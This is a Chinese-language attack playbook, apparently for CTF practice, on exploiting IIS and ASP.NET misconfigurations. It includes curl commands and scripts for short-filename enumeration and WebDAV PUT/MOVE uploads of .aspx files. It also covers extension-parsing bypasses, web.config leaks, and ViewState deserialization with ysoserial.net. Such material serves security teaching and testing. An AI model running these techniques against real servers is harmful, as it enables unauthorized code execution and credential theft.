---
title: IIS 配置错误利用
categories: ["web"]
topics: ["短文件名枚举", "WebDAV", "扩展名解析", "PUT 写权限", "ViewState 与调试"]
signals: ["X-Powered-By: ASP.NET", "Microsoft-IIS", "web.config", "WebDAV", "ViewState", "~1"]
load_when: "目标响应头出现 Microsoft-IIS 或 X-Powered-By: ASP.NET，需要枚举短文件名、试 PUT/WebDAV 写文件、利用扩展名解析差异或 ViewState 反序列化时使用。"
---

# IIS 配置错误利用

> **适用版本**：IIS 5.1/6.0（Windows Server 2003）、IIS 7.0–7.5（2008/2008 R2）、IIS 8.x（2012）、IIS 10（2016/2019/2022）；ASP.NET 1.1–4.8
> **最后更新**：2026-12-05
> **覆盖**：短文件名（~1）枚举、WebDAV、扩展名解析差异（asp/asa/cer/cdx）、PUT 与写权限、ASP.NET 调试与 ViewState、IIS 6.0 与 7+ 的架构差异
> **参考**：Microsoft Learn IIS 文档、IIS.net 配置参考、ASP.NET ViewState 文档、iis短文件名研究（wooyun 时代公开思路）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：响应头 `Server: Microsoft-IIS/10.0`、`X-Powered-By: ASP.NET`、`X-AspNet-Version: 4.0.30319`；错误页是 IIS 的蓝色/白色详细错误页；静态资源带 `?v=` 但路径形如 `/ScriptResource.axd`、`/WebResource.axd`；目录返回 `Directory Listing Denied` 或 `403 - Forbidden`。

**5 分钟命令清单**：

```bash
# 1. 版本与栈
curl -sSI http://TARGET/ | grep -iE 'server|x-powered-by|x-aspnet-version|x-aspnetmvc-version'

# 2. 短文件名枚举（404 与 400 的差异是关键）
curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET/a*~1***/.aspx'
curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET/web~1.con'
curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET/*~1*/a.aspx'

# 3. WebDAV / PUT 探活
curl -sS -X OPTIONS http://TARGET/ -i | grep -iE 'allow|dav|public'
curl -sS -X PUT http://TARGET/poc.txt -d 'hello' -o /dev/null -w 'PUT %{http_code}\n'
curl -sS -X PROPFIND http://TARGET/ -H 'Depth: 1' -o /dev/null -w 'PROPFIND %{http_code}\n'

# 4. 常见配置与备份
for p in web.config web.config.bak web.config.old aspnet_client/ \
         bin/ App_Data/ App_Code/ Global.asax trace.axd elmah.axd; do
  code=$(curl -s -o /dev/null -w '%{http_code}:%{size_download}' "http://TARGET/$p")
  echo "$code  $p"
done

# 5. ASP.NET 调试面
curl -sS 'http://TARGET/Trace.axd' -o /dev/null -w 'trace %{http_code}\n'
curl -sS 'http://TARGET/elmah.axd' -o /dev/null -w 'elmah %{http_code}\n'
curl -sS http://TARGET/ | grep -oE '__VIEWSTATE[^>]{0,120}' | head -3
```

| 现象 | 推断 |
| --- | --- |
| `Server: Microsoft-IIS/6.0` | Windows Server 2003 时代，重点看 `*.asp;.jpg` 分号解析与 WebDAV 默认开启 |
| `Server: Microsoft-IIS/7.5` 且 `X-Powered-By: ASP.NET` | 2008 R2，短文件名仍存在，`web.config` 可读是常见点 |
| `OPTIONS` 返回 `Allow: OPTIONS, TRACE, GET, HEAD, POST, PUT, DELETE` | WebDAV 开启，优先试 PUT 上传与 MOVE/COPY |
| `PUT` 返回 200/201 | 目录可写，直接落 `.aspx` 或 `.config`（后者可改配置） |
| `PUT` 返回 401 且带 `WWW-Authenticate: NTLM` | 需认证，但可试匿名写与其他目录；NTLM 可做中继 |
| `/bin/`、`/App_Data/` 返回 403 而非 404 | 目录存在，说明是标准 ASP.NET 项目结构，重点找 `App_Data` 下的 mdb/sqlite |
| `/trace.axd` 或 `/elmah.axd` 返回 200 | 调试面板开启，直接读请求/异常/连接串 |
| 错误页显示 `500.19` 与 `web.config` 行号 | 配置错误泄露了文件路径与配置片段 |

## 核心知识点

### 短文件名（~1）枚举

NTFS 为兼容 8.3 文件名，会为长文件名生成 `PROGRA~1` 形式的短名。IIS 在处理带 `~` 的请求时若目标存在会返回不同状态码，从而可枚举目录与文件名。判定特征：

- `GET /a*~1***/.aspx` → 400（请求语法错误）说明星号通配被接受但未命中；404 表示路径不存在；**200/403** 表示短名存在。
- 精确到位的探测：`/web~1.con`（对应 `web.config` 的短名）返回 200/403 即存在；`/a~1.aspx`、`/b~1.txt` 逐个字符猜解。

```bash
# 逐字符猜文件名（经典思路，按位扩展）
# 1) 先确认存在前缀：/a~1*/.aspx 返回 400 说明有 a 开头文件
# 2) 再逐位追加：/ab~1*/.aspx、/abc~1*/.aspx ...
# 3) 命中后转 404 vs 400 的差异判断
for c in a b c d e f g h i j k l m n o p q r s t u v w x y z; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "http://TARGET/${c}~1*/.aspx")
  echo "$c -> $code"
done
```

需要的两个前置条件：目标在 NTFS 卷上且未禁用 8.3 名称生成（`fsutil 8dot3name query`）；IIS 未拦截 `~` 字符。IIS 7.5+ 默认仍可触发，仅在 URLScan 或自定义 `requestFiltering` 显式拒绝 `~` 时失效。

### WebDAV

IIS 的 WebDAV 模块（`WebDAVModule`）在 IIS 7+ 为可选，但大量老站与「文件服务器」类应用开着。可用的方法：`PROPFIND`（列目录）、`PUT`（写文件）、`DELETE`（删文件）、`MOVE`/`COPY`（改名，用于把 `.txt` 改成 `.aspx` 绕过上传限制）、`MKCOL`（建目录）。

```bash
# 1) 列目录
curl -sS -X PROPFIND http://TARGET/ -H 'Depth: 1' -H 'Content-Type: text/xml' \
  --data-binary '<?xml version="1.0"?><D:propfind xmlns:D="DAV:"><D:prop><D:displayname/><D:getcontentlength/></D:prop></D:propfind>'

# 2) 写文本 → 改名为可执行扩展
curl -sS -X PUT http://TARGET/x.txt -d '<%@ Page Language="C#"%><%Response.Write("poc");%>' -w '\nPUT %{http_code}\n'
curl -sS -X MOVE http://TARGET/x.txt -H 'Destination: http://TARGET/x.aspx' -w 'MOVE %{http_code}\n'
curl -sS http://TARGET/x.aspx
```

若 `PUT` 被拒但 `MOVE`/`COPY` 可用，可从已有静态文件复制并改名；若 `PROPFIND` 有响应但 `PUT` 403，说明 WebDAV 作者规则限制了写，转 `web.config` 写入或 `App_Data` 落点。

### 扩展名解析差异

IIS 按「请求的扩展名」映射 handler，历史上有几类可被利用的顺序与后缀：

- **`;` 分号截断（IIS 6.0 经典）**：`/shell.asp;.jpg` 会被 IIS 6 解析为 `shell.asp`（因为它在分号处截断取扩展名），而扩展名校验（如只看最后一段）会认为是 `.jpg`。
- **`.asa` / `.cer` / `.cdx`**：IIS 默认把这些映射到 ASP.DLL（`asp.dll`），因此 `shell.asa`、`shell.cer`、`shell.cdx` 都可能被当作 ASP 执行。`.cer` 有时仅映射到 `application/x-x509-ca-cert`，视安装的证书服务而定。
- **`.config`**：IIS 7+ 默认拒绝请求 `web.config`（403.14/404），但 `web.config.bak`、`web.config.txt`、`web.config.old` 未被拒绝，可直接读；部分配置下 `*.config` 的 MIME 映射可被绕过读源码，其中含连接串。
- **`.aspx.` 尾点**：`/shell.aspx.` 在 Windows 上会被路径规范化去掉尾点，但 handler 匹配可能已按 `.aspx` 完成，导致校验绕过。
- **`::$DATA`（NTFS ADS）**：`/shell.asp::$DATA` 可绕过「必须以 .asp 结尾」的检查，IIS 仍解析为 `shell.asp`。

### PUT 与写权限

IIS 本身不默认允许 PUT，开启它的场景包括：显式配置 `WebDAV` 的 `<authoring>`、某些「文件上传」应用把目录给了 `Write` 权限、或者 FTP 目录被映射为网站。判断方法：`OPTIONS` 看 `Allow` 是否含 `PUT`，再实际 `PUT` 一个小文件看 201/200。成功后可写的目标按危害排序：`web.config`（加 `<handlers>` 或 `<httpErrors>` 指向恶意页）> `.aspx`（若目录允许脚本执行）> `App_Data/*.mdf`（若后续有 attach 逻辑）> `bin/*.dll`（需要应用池回收，风险高）。

### ASP.NET 调试与 ViewState

`__VIEWSTATE` 是 base64 的序列化对象，服务端 `machineKey` 校验 MAC。若目标 `machineKey` 泄露（`web.config` 可读）或使用默认/弱 key（`AutoGenerate` + 已知机器的 `DecryptionKey`），即可构造恶意 ViewState 触发反序列化（`TypeConfuseDelegate`/`TextFormattingRunProperties` 等 gadget 链）。判定：

- 页面有 `__VIEWSTATE` 且 `__VIEWSTATEGENERATOR`，说明是 WebForms；
- `__EVENTVALIDATION` 存在说明开了事件校验；
- `web.config` 里 `<machineKey validationKey=... decryptionKey=...>` 若为固定值即可利用；
- `trace.axd` / `elmah.axd` 可读时常伴随连接串与路径泄露。

IIS 6.0 与 7+ 的差异：6.0 是 `inetinfo.exe` 单进程、ASP.NET 通过 ISAPI 扩展运行、默认开启 WebDAV 与 `;` 截断、有 `Microsoft-IIS/6.0` 的 `Server` 头；7+ 是模块化管道（`IIS_IUSRS` 权限、`applicationHost.config` 分层配置）、默认关闭 WebDAV、默认拒绝 `.config` 请求、支持 `requestFiltering` 与 `URL Rewrite`。因此 6.0 优先打 `;` 截断与 WebDAV，7+ 优先打短文件名、`web.config` 泄露与 ViewState。

## 攻击链与解题流程

### Step 1 指纹与版本判定
**目的**：决定走 6.0 老链（分号/WebDAV）还是 7+ 新链（短名/config/ViewState）。
**命令**：`curl -sSI http://TARGET/ | grep -iE 'server|x-aspnet'`；`curl -sS http://TARGET/nonexistent -o /tmp/e.html`，检查错误页里的 IIS 版本与 `.NET` 版本；`curl -sS http://TARGET/WebResource.axd?d=x` 看是否 500 带堆栈。
**前提**：HTTP 可达。
**失败分支**：加了 CDN/WAF 导致 `Server` 头被改写 → 用错误页特征、`ASP.NET_SessionId` cookie 名、`/ScriptResource.axd` 探活来旁证；仍无法判定则同时跑两条链的探测。

### Step 2 目录与文件发现
**目的**：找到可写的上传目录、可读的 `web.config`、以及隐藏的管理入口。
**命令**：`ffuf -u http://TARGET/FUZZ -w common.txt -mc all -fs 0`；短名探测脚本（见模板 1）；`curl -sS http://TARGET/web.config.bak`。
**前提**：目标未做全站 404 统一化，或可通过长度/状态码区分。
**失败分支**：全站返回同一个 200 页面 → 改用 `-fs`（按响应长度过滤）与差异对比；短名探测全 400/404 → 说明 8.3 已禁用或 `~` 被 requestFiltering 拦，转 Step 3。

### Step 3 写权限获取
**目的**：在 Web 根下落地一个可执行文件。
**命令**：`OPTIONS` 确认 WebDAV；`PUT /x.txt` + `MOVE` 到 `.aspx`；或找应用自带上传点（头像、导入、编辑器）试 `.asa`/`.cer`/`.cdx`。
**前提**：WebDAV 开启或存在上传功能且扩展名校验弱。
**失败分支**：`PUT` 403 但 `PROPFIND` 200 → 试 `MKCOL` 建目录后再 PUT；上传被扩展名拦 → 用 `;` 截断（仅 6.0）、`::$DATA`、尾点、`.asa` 等变体；全部失败则转 Step 4 找配置泄露做「只读拿 flag」。

### Step 4 配置与凭据泄露
**目的**：在无法写文件时，通过读取配置拿到数据库凭据、`machineKey` 或 flag。
**命令**：`curl -sS http://TARGET/web.config.bak | grep -iE 'connectionString|machineKey|appSettings'`；`curl -sS http://TARGET/App_Data/`；`curl -sS http://TARGET/trace.axd`。
**前提**：备份文件或调试端点存在。
**失败分支**：`web.config` 全被拒 → 试 `web.config.`、`web.config::$DATA`、`/web.config%20`、`/WEB.CONFIG`（Windows 大小写不敏感）；再不行从 `.bak`/`.old`/`~` 变体与站点备份包入手。

### Step 5 ViewState 反序列化或数据库落地
**目的**：把泄露的 `machineKey` 或数据库凭据转成 RCE 或 flag。
**命令**：用 `ysoserial.net` 生成 `-g TypeConfuseDelegate -f LosFormatter` 的 payload，按目标 `validationKey`/`decryptionKey` 与 `validation` 算法（`SHA1`/`AES`）生成 `__VIEWSTATE`，POST 回页面。
**前提**：已拿到 `machineKey` 且目标为 WebForms 且 `enableViewStateMac` 未强制（或 key 已知可正确签名）。
**失败分支**：返回 `Viewstate MAC validation failed` → 检查算法与 key 是否正确、`decryption="AES"` 是否匹配；若页面非 WebForms，改用数据库落地：连上 SQL Server 后 `xp_cmdshell` 或写文件到 Web 根。

## 常见变体与绕过

- **`web.config` 读取变形**：`/web.config.`、`/web.config::$DATA`、`/web.config%00.aspx`、`/WEB.CONFIG`、`/web.config/`（目录形式）、`/.%2fweb.config`；IIS 7+ 的 `requestFiltering` 只拦精确名，变体常漏。
- **短名探测的假阳性**：IIS 对 `*` 与 `~` 的处理在不同补丁级别不同，400 也可能只是语法错误；必须与已知不存在的路径（如 `/zzzz*~1*/.aspx`）对比基线。
- **`;` 截断只对 IIS 6.0 有效**：7+ 的 `asp.dll` 不做分号截断，误用在 7+ 上只会得到 404。
- **`.cer` 双重语义**：既可能是 ASP handler，也可能是证书 MIME；用 `Content-Type` 与实际是否执行来判定，不要只看扩展名。
- **WebDAV 的 `Translate: f` 头**：部分服务端在 `PUT` 时需 `Translate: f` 才按原始内容处理，否则会被解释为脚本；加头再试。
- **NTLM 中继**：`PUT` 返回 401 + NTLM 时，可用 `ntlmrelayx` 中继到其他 SMB/HTTP 服务；CTF 里通常是提示存在但不必真打。
- **`App_Data` 下的 `*.mdb`**：Access 数据库可被下载后直接读表；若应用用 `|DataDirectory|` 连接串，注意路径是 `App_Data`。
- **ASP.NET 的 `__VIEWSTATE` 加密**：`ViewStateEncryptionMode="Always"` 时即使无 MAC 问题也需 `decryptionKey`，不能只靠 `validationKey`。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| curl | 方法探测、PUT/PROPFIND | 注意 `-X` 与方法区分 |
| ffuf / dirsearch | 目录枚举 | 用 `-mc all` + 长度过滤 |
| ysoserial.net | ViewState/.NET 反序列化 | `-p ViewState -g TypeConfuseDelegate` |
| davtest | WebDAV 方法批量测试 | 老工具但直观 |
| iis短文件名脚本 | `~1` 枚举 | 自写 Python 更可控 |
| sqlmap | 连接串拿到后的利用 | `--dbms=mssql --os-shell` |

### 模板 1：短文件名字符枚举

```python
#!/usr/bin/env python3
# iis_shortname.py http://target/  —— 逐位猜解首层短文件名
import sys, string, requests
base = sys.argv[1].rstrip('/')
chars = string.ascii_lowercase + string.digits + '_-'
s = requests.Session()
def probe(path):
    try:
        r = s.get(base + path, timeout=6, allow_redirects=False)
        return r.status_code
    except Exception:
        return -1
found = []
for c in chars:
    # 命中特征：状态码 400（语法通过但未匹配到具体文件）与 404 的差异因补丁而异，
    # 更稳的判定是「存在前缀时 400，不存在时 404」
    code = probe(f'/{c}*~1***/.aspx')
    if code == 400:
        found.append(c)
print('first chars:', ''.join(found))
for prefix in found:
    cur = prefix
    for _ in range(6):
        nxt = None
        for c in chars:
            if probe(f'/{cur}{c}~1*/.aspx') == 400:
                nxt = c; break
        if not nxt: break
        cur += nxt
    print('candidate:', cur, '~1')
```

### 模板 2：WebDAV 上传 + 改名

```bash
#!/usr/bin/env bash
# dav_shell.sh http://target/ <payload.aspx 内容文件>
T=${1%/}; F=${2:?payload file}
curl -sS -X OPTIONS "$T/" -i | grep -i allow
curl -sS -X PUT "$T/up.txt" --data-binary "@$F" -w '\nPUT %{http_code}\n'
curl -sS -X MOVE "$T/up.txt" -H "Destination: $T/up.aspx" -w 'MOVE %{http_code}\n'
curl -sS "$T/up.aspx"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 400 当「文件存在」 | 全字符都 400，误判一片 | 用不存在的基线路径对比：`/zzzz*~1*/.aspx` 应返回 404 |
| 在 IIS 7+ 上试 `shell.asp;.jpg` | 一直 404 | 查 `Server` 头，7+ 改试短名与 `web.config` |
| `PUT` 200 但访问是 403 | 以为上传失败 | 检查目录的「执行」权限与 handler 映射，`.txt` 能写不代表 `.aspx` 能跑 |
| `web.config` 直接 404 | 放弃读取 | 试 `.bak`、`::$DATA`、尾点、大小写变体与备份包 |
| ViewState 打不进去 | `MAC validation failed` | 核对 `validationKey`/`decryptionKey` 与算法（SHA1/AES/3DES） |
| 把 `X-AspNet-Version` 当 IIS 版本 | 判断错代 | `X-AspNet-Version` 是 .NET 运行时版本，IIS 版本看 `Server` 头 |
| `PROPFIND` 200 但 `PUT` 405 | 认为 WebDAV 全开 | 不同方法有独立授权，逐个测 `PUT/PROPFIND/MKCOL/MOVE` |
| 短名猜解把 `~1` 位置搞错 | 拼出的名字永远 404 | 格式固定为 `<name>~<n><ext>`，长名要带 `~1` 后再接扩展名 |

## 进阶方向

- **IIS 6.0 专项**：`/aspnet_client/` 下的 `system_web` 目录可读、`IISADMPWD` 目录（密码修改页）、`_vti_bin/` 的 FrontPage 扩展（含 `shtml.dll` 的 SSI 执行）、以及 `;` 截断组合技。
- **`requestFiltering` 绕过**：`security.requestFiltering` 的 `denyUrlSequences` 只做字符串匹配，`%2e`、`%2f`、双写、`%c0%ae` 等编码差异可能绕过。
- **ViewState 链构造**：`TypeConfuseDelegate`、`TextFormattingRunProperties`、`ActivitySurrogateSelector` 的选择取决于 .NET 版本与可用程序集；`ysoserial.net` 的 `-p ViewState` 会自动处理 LosFormatter 包装。
- **ASP.NET MachineKey 路径**：`AutoGenerate` 模式下 key 存在 `%windir%\Microsoft.NET\Framework\v4.0.30319\Temporary ASP.NET Files` 或注册表；`IsolateApps` 与 `Validation` 算法差异影响利用。
- **IIS 短名 + 备份文件**：短名枚举常能挖出 `web~1.con`（`web.config`）、`global~1.asax`、`bin~1` 等，与备份包组合可完整拿源码。
- **Shared Configuration 与 UNC**：`applicationHost.config` 指向 UNC 路径时可被 SMB 中继窃取凭据（PetitPotam 类思路在 IIS 场景的变体）。

## 参考来源

1. Microsoft Learn: IIS Configuration Reference — https://learn.microsoft.com/en-us/iis/configuration/（访问于 2026-12-05）
2. Microsoft Learn: WebDAV in IIS — https://learn.microsoft.com/en-us/iis/configuration/system.webserver/webdav/（访问于 2026-12-05）
3. Microsoft Learn: ASP.NET ViewState Overview — https://learn.microsoft.com/en-us/aspnet/web-forms/overview/performance-and-caching/viewstate-overview（访问于 2026-12-05）
4. Microsoft Learn: machineKey Element — https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/cryptography/machinekey-element（访问于 2026-12-05）
5. Microsoft Learn: Request Filtering — https://learn.microsoft.com/en-us/iis/configuration/system.webserver/security/requestfiltering/（访问于 2026-12-05）
6. ysoserial.net (ViewState payloads) — https://github.com/pwntester/ysoserial.net（访问于 2026-12-05）
7. Microsoft Learn: IIS 6.0 Architecture — https://learn.microsoft.com/en-us/previous-versions/iis/6.0-sdk/ms525729(v=vs.90)（访问于 2026-12-05）
8. Microsoft Security Response Center Blog — https://msrc.microsoft.com/blog/（访问于 2026-12-05）
9. OWASP WSTG: Test HTTP Methods — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/06-Test_HTTP_Methods（访问于 2026-12-05）
